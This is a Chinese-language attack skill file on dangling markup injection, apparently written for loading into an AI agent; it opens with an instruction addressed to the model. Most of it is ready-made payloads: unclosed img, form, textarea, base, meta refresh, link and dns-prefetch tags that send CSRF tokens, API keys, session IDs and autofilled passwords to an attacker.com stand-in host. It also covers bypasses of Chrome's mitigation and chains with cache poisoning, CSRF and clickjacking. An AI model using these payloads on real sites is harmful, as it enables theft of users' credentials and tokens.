---
name: dangling-markup-injection
description: >-
  悬空标签注入——HTML 注入可行但 JavaScript 执行被阻断（CSP 等）时用，经图片、表单、base、meta refresh 等向量外泄。
category: web
layer: technique
tags: [technique, web, dangling, markup, injection]
---

# 技能：悬空标签注入——无需 JavaScript 的数据外泄

> **AI 加载指令**：未闭合 img/form/base/meta/link/table 标签的悬空标签外泄、可窃取内容（CSRF token、预填充表单值、敏感内容）、浏览器特定行为、与其他攻击的组合。CSP 拦截脚本时基础模型常误判"不可利用"——悬空标签正是答案。

## 0. 相关路由
- [xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md)——完整 XSS 可行时（无需悬空标签）
- [csp-bypass-advanced](../csp-bypass-advanced/SKILL.md)——CSP 拦截 JS 执行时，悬空标签绕过脚本限制
- [csrf-cross-site-request-forgery](../csrf-cross-site-request-forgery/SKILL.md)——窃取 CSRF token 以实施后续 CSRF
- [crlf-injection](../crlf-injection/SKILL.md)——CRLF 使 HTTP 响应中可实现 HTML 注入时
- [web-cache-deception](../web-cache-deception/SKILL.md)——悬空标签 + 缓存投毒放大攻击时

## 1. 何时使用
条件：①有 HTML 注入点（反射型/存储型）②JS 执行被阻断（CSP 拦截内联脚本和事件处理器；净化器剥离 `<script>`/`onerror`/`onload`；WAF 拦截已知 XSS 模式）③注入点之后页面含敏感数据（CSRF token、预填充表单值/邮箱/用户名/API key、隐藏字段会话标识符、敏感用户内容）。核心：无需 JS，只需让浏览器发出 URL 中含数据的请求。

## 2. 核心技术
注入未闭合 HTML 标签，其 src/href/action 指向你的服务器；未闭合的属性引号"吞噬"后续内容直到匹配引号。
```
注入前：<div>Hello USER_INPUT</div> <form><input type="hidden" name="csrf" value="SECRET_TOKEN_123"><input type="text" name="email" value="user@target.com"></form>
payload：<img src="https://attacker.com/collect?
生成：<div>Hello <img src="https://attacker.com/collect?</div> <form>...</form> —— 浏览器把 collect? 到下一个 " 间的内容当 URL，隐藏的 CSRF token 和 email 成为查询字符串。
```

## 3. 外泄向量
3.1 图片（最常见）：双引号 `<img src="https://attacker.com/collect?`；单引号 `<img src='https://attacker.com/collect?`；反引号(仅IE旧版) ``<img src=`https://attacker.com/collect?``。浏览器发 GET，被吞噬内容作查询参数。拦截：`img-src` CSP。

3.2 表单 action 劫持：`<form action="https://attacker.com/collect"><button>点击继续</button><!--` —— 下一个 `</form>` 闭合攻击者表单，其间输入字段成其一部分，用户交互时提交给攻击者。拦截：`form-action` CSP。即使无用户交互，若有提交按钮或 JS 自动提交也会自动提交。

3.3 Base 标签劫持：`<base href="https://attacker.com/">` —— 后续相对 URL 解析到攻击者服务器：`<script src="/js/app.js">`→`https://attacker.com/js/app.js`；`<a href="/profile">`→`https://attacker.com/profile`；`<form action="/submit">`→`https://attacker.com/submit`。拦截：`base-uri` CSP。

3.4 Meta Refresh：`<meta http-equiv="refresh" content="0;url=https://attacker.com/collect?` —— 整页重定向并在 URL 带被吞噬内容。拦截：`navigate-to` CSP（很少设置），有些浏览器有 CSP 时忽略 meta refresh。

3.5 Link/Stylesheet：`<link rel="stylesheet" href="https://attacker.com/collect?` —— URL 作为 CSS 资源请求泄露内容。拦截：`style-src` CSP。

3.6 表格背景（旧版）：`<table background="https://attacker.com/collect?` —— 支持 table background 属性的旧版浏览器。拦截：`img-src` CSP。

3.7 Video/Audio poster：`<video poster="https://attacker.com/collect?`、`<audio src="https://attacker.com/collect?`。拦截：`media-src`/`img-src` CSP。

## 4. 可以窃取什么
| 目标数据 | 在页面中的形式 | 窃取技术 |
|---|---|---|
| CSRF token | `<input type="hidden" name="csrf" value="...">` | 表单前放置悬空 `<img src=` |
| 预填充邮箱 | `<input value="user@example.com">` | input 前放置悬空标签 |
| 页面中的 API key | 内联脚本 `var apiKey = "sk-..."` | script 块前放置悬空标签 |
| 隐藏字段中的会话 ID | `<input name="session" value="...">` | 表单前放置悬空标签 |
| 自动填充的密码 | 浏览器自动填充密码字段 | 名称匹配的 `<form action=attacker>` |
| OAuth state/token | URL 参数或隐藏表单字段 | 授权页面上放置悬空标签 |
| 内部 URL/路径 | 链接、脚本源、API 端点 | `<base>` 劫持捕获所有相对 URL |

## 5. 浏览器特定行为
| 浏览器 | 行为 |
|---|---|
| **Chrome/Chromium** | 拦截 `<img>` src 含 `<` 或换行的悬空标签（Chrome 60+）；仍允许 `<form action>`、`<base>`、`<link>` |
| **Firefox** | 图片源更宽松，属性值允许换行 |
| **Safari** | 与 Chrome 限制类似，某些边缘情况不同 |
| **Edge (Chromium)** | 与 Chrome 相同 |
Chrome 拦截条件：URL 属性值含 `<` 字符（吞噬了 HTML 标签）或换行符（`\n`、`\r`）。绕过：用 `<form action>` 代替 `<img src>`（拦截只针对特定标签）。

## 6. 高级技术
- 选择性吞噬：页面用 `"` 就用 `'` 注入（反之亦然），精确控制吞噬停止处。
- Textarea + Form：`<form action="https://attacker.com/collect"><textarea name="data">` —— 未闭合 textarea 把后续 HTML 当纯文本吞噬，表单提交时发送给攻击者。
- 注释/Style 悬空：`<!-- ` 不加 `-->` 吞噬所有内容（隐藏页面内容，不外泄）；`<style>` 未闭合把页面当 CSS，结合 `@import url("https://attacker.com/?` 外泄。
- Window.name：`<iframe src="https://target.com/page" name="` —— name 属性吞噬内容，`window.name` 导航后跨源保留。

## 7. 局限性
| 局限 | 细节 |
|---|---|
| 仅限同源内容 | 只能捕获同一 HTTP 响应中的内容 |
| 引号匹配 | 吞噬在下一个匹配引号处停止——可能无法到达目标数据 |
| CSP img-src/form-action | 严格 CSP 可拦截大多数外泄向量 |
| Chrome 缓解措施 | 拦截 URL 含 `<` 或换行的 `<img src=` |
| 注入点必须在目标数据之前 | 只能捕获 HTML 源码顺序中注入之后的内容 |
| 内容编码 | 捕获内容中 URL 不安全字符可能被破坏 |

## 8. 组合攻击
- 开放重定向：`1. 注入 <img src="https://target.com/redirect?url=https://attacker.com/collect?`；`2. 开放重定向使请求在某些 CSP 检查中成为"同源"`；`3. 重定向将捕获数据发给攻击者`。
- 缓存投毒：`1. 找反射型 HTML 注入点`；`2. 注入悬空标签 payload`；`3. 响应被缓存→所有用户看到悬空标签`；`4. 所有受害者 token/数据被外泄`——反射型转为存储型/持久化。
- CSRF：`1. 悬空标签窃取 CSRF token`；`2. 用 token 执行 CSRF`；`3. 即使 token 实现得当也能 CSRF`。
- 点击劫持：`1. 注入 <form action="https://attacker.com/collect"><textarea name="data">`；`2. 页面放入框架（frame-ancestors 允许）`；`3. 点击劫持覆盖层诱导点击"提交"`；`4. 表单提交所有捕获内容给攻击者`。

## 9. 判据速查
- 上下文：属性值内→先跳出 `"><img src="https://attacker.com/collect?`；标签内容内→直接 `<img src="https://attacker.com/collect?`；script 块内→先闭合 `</script><img src="...`。
- 数据：CSRF token→高价值→CSRF 攻击；PII→数据窃取；API key/密钥→账户失陷；注入点后无敏感数据→无用，检查其他页面。
- CSP 选向量：无/宽松→`<img src="...`；img-src 受限→form-action 不受限用 `<form action="attacker"><textarea name=d>`、base-uri 不受限用 `<base href="attacker">`、style-src 不受限用 `<link rel=stylesheet href="...`；全严格→meta refresh `<meta http-equiv="refresh" content="0;url=attacker?`、DNS 预取 `<link rel=dns-prefetch href="//data.attacker.com">`、iframe Window.name `<iframe name="...`；都不行→尝试其他方法。
- Chrome 缓解：避免带 `<`/换行的 `<img src=`；改用 `<form action=>`/`<base href=>`（不被拦截）；Firefox 更宽松作回退。
- 引号：目标用双引号→用单引号注入 `<img src='...`；目标用单引号→用双引号 `<img src="...`；混合→两种都测。
- 放大：响应被缓存→投毒缓存多受害者窃取；存储型→每次浏览外泄；仅反射型→钓鱼链接投递。

## 10. 技巧笔记（AI 易忽略）
1. CSP 拦截脚本但存在 HTML 注入→悬空标签就是答案，不需要 JavaScript。
2. Chrome 缓解针对特定标签：`<img src=` 被缓解，但 `<form action=>`、`<base href=>`、`<meta http-equiv=refresh>` 没有——务必尝试其他向量。
3. 引号类型至关重要：页面用 `"` 就用 `'` 注入（反之亦然），选错=捕获无用内容。
4. 注入点必须在 HTML 源码中位于目标数据**之前**；CSRF token 在注入点上方则无法捕获。
5. `<textarea>` 最被低估：未闭合 textarea 把后续 HTML 当纯文本吞噬，配合 form action 劫持在 img-src 受限时最可靠。
6. Window.name 跨源保留：注入 iframe 后 `window.name` 跨源导航后依然存在——稀有的跨源数据通道。
7. DNS 预取外泄在严格 CSP 下也有效：`<link rel=dns-prefetch href="//stolen-data.attacker.com">` 触发 DNS 查询，CSP 无法拦截；每标签约 253 字符，足以容纳 token。
